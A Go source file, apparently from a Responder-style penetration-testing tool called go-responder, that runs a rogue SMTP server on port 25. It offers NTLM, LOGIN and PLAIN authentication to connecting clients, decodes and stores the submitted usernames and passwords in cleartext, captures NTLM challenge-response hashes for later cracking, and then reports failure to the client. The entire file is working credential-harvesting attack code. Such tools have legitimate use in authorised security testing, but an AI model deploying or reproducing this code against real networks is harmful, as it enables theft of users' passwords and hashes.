package server

import (
	"bufio"
	"encoding/base64"
	"fmt"
	"net"
	"strings"
	"time"

	"go-responder/internal/core"
)

func ServeSMTP(ifaceIP net.IP) {
	ln, err := net.Listen("tcp4", fmt.Sprintf("%s:25", ifaceIP))
	if err != nil {
		core.LogError("SMTP listen :25 - %v (need root?)", err)
		return
	}
	core.LogInfo("SMTP listening on %s:25", ifaceIP)
	for {
		c, err := ln.Accept()
		if err != nil {
			continue
		}
		go HandleSMTP(c)
	}
}

func HandleSMTP(c net.Conn) {
	defer c.Close()
	c.SetDeadline(time.Now().Add(60 * time.Second))

	challenge := core.GetChallenge()
	w := bufio.NewWriter(c)
	r := bufio.NewReader(c)
	send := func(msg string) { fmt.Fprintf(w, "%s\r\n", msg); w.Flush() }

	send("220 " + core.SessionMachineName + " ESMTP")

	for {
		line, err := r.ReadString('\n')
		if err != nil {
			return
		}
		line = strings.TrimRight(line, "\r\n")
		upper := strings.ToUpper(line)

		switch {
		case strings.HasPrefix(upper, "EHLO") || strings.HasPrefix(upper, "HELO"):
			var mechs []string
			if core.SMTPAuthNTLM {
				mechs = append(mechs, "NTLM")
			}
			if core.SMTPAuthLogin {
				mechs = append(mechs, "LOGIN")
			}
			if core.SMTPAuthPlain {
				mechs = append(mechs, "PLAIN")
			}
			send("250-" + core.SessionMachineName)
			if len(mechs) > 0 {
				send("250-AUTH " + strings.Join(mechs, " "))
			}
			send("250 OK")

		case core.SMTPAuthLogin && (upper == "AUTH LOGIN" || strings.HasPrefix(upper, "AUTH LOGIN ")):
			var userB64 string
			if strings.Contains(line, " ") {
				parts := strings.SplitN(line, " ", 3)
				if len(parts) == 3 {
					userB64 = parts[2]
				}
			}
			if userB64 == "" {
				send("334 VXNlcm5hbWU6") // "Username:"
				u, err := r.ReadString('\n')
				if err != nil {
					return
				}
				userB64 = strings.TrimRight(u, "\r\n")
			}
			send("334 UGFzc3dvcmQ6") // "Password:"
			p, err := r.ReadString('\n')
			if err != nil {
				return
			}
			passB64 := strings.TrimRight(p, "\r\n")

			userBytes, _ := base64.StdEncoding.DecodeString(userB64)
			passBytes, _ := base64.StdEncoding.DecodeString(passB64)
			if len(userBytes) > 0 {
				core.LogVerbose("SMTP AUTH LOGIN from %s", c.RemoteAddr())
				core.SaveCleartext("SMTP", c.RemoteAddr().String(), string(userBytes), "", string(passBytes))
			}
			send("535 5.7.8 Authentication failed")
			return

		case core.SMTPAuthPlain && (upper == "AUTH PLAIN" || strings.HasPrefix(upper, "AUTH PLAIN ")):
			var token string
			if strings.Contains(line, " ") {
				parts := strings.SplitN(line, " ", 3)
				if len(parts) == 3 {
					token = parts[2]
				}
			}
			if token == "" {
				send("334 ")
				t, err := r.ReadString('\n')
				if err != nil {
					return
				}
				token = strings.TrimRight(t, "\r\n")
			}
			// RFC 4616: message = [authzid] NUL authcid NUL passwd
			if raw, err := base64.StdEncoding.DecodeString(token); err == nil {
				fields := strings.SplitN(string(raw), "\x00", 3)
				if len(fields) == 3 {
					core.LogVerbose("SMTP AUTH PLAIN from %s", c.RemoteAddr())
					core.SaveCleartext("SMTP", c.RemoteAddr().String(), fields[1], "", fields[2])
				}
			}
			send("535 5.7.8 Authentication failed")
			return

		case core.SMTPAuthNTLM && (upper == "AUTH NTLM" || strings.HasPrefix(upper, "AUTH NTLM ")):
			var token string
			if strings.Contains(line, " ") {
				parts := strings.SplitN(line, " ", 3)
				if len(parts) == 3 {
					token = parts[2]
				}
			}
			if token == "" {
				send("334 ")
				token, err = r.ReadString('\n')
				if err != nil {
					return
				}
				token = strings.TrimRight(token, "\r\n")
			}

			raw, err := base64.StdEncoding.DecodeString(token)
			if err != nil {
				send("535 5.7.8 Authentication failed")
				return
			}
			ntlm := core.FindNTLMSSP(raw)
			if len(ntlm) < 12 || core.NTLMMsgType(ntlm) != 1 {
				send("535 5.7.8 Authentication failed")
				return
			}
			core.LogVerbose("SMTP NTLM Type1 from %s", c.RemoteAddr())
			ntlmChallenge := core.BuildNTLMChallenge(challenge, core.SessionDomain, core.SessionMachineName)
			send("334 " + base64.StdEncoding.EncodeToString(ntlmChallenge))

			type3Line, err := r.ReadString('\n')
			if err != nil {
				return
			}
			type3Line = strings.TrimRight(type3Line, "\r\n")
			raw3, _ := base64.StdEncoding.DecodeString(type3Line)
			ntlm3 := core.FindNTLMSSP(raw3)
			if len(ntlm3) >= 12 && core.NTLMMsgType(ntlm3) == 3 {
				hash, user, domain, ws, ntlmVer, err := core.ParseNTLMAuthenticate(ntlm3, challenge)
				if err == nil {
					core.SaveCaptureWithHost("SMTP", c.RemoteAddr().String(), user, domain, ws, ntlmVer, hash)
				}
			}
			send("535 5.7.8 Authentication credentials invalid")
			return

		case upper == "QUIT":
			send("221 2.0.0 Bye")
			return

		default:
			send("502 Command not implemented")
		}
	}
}
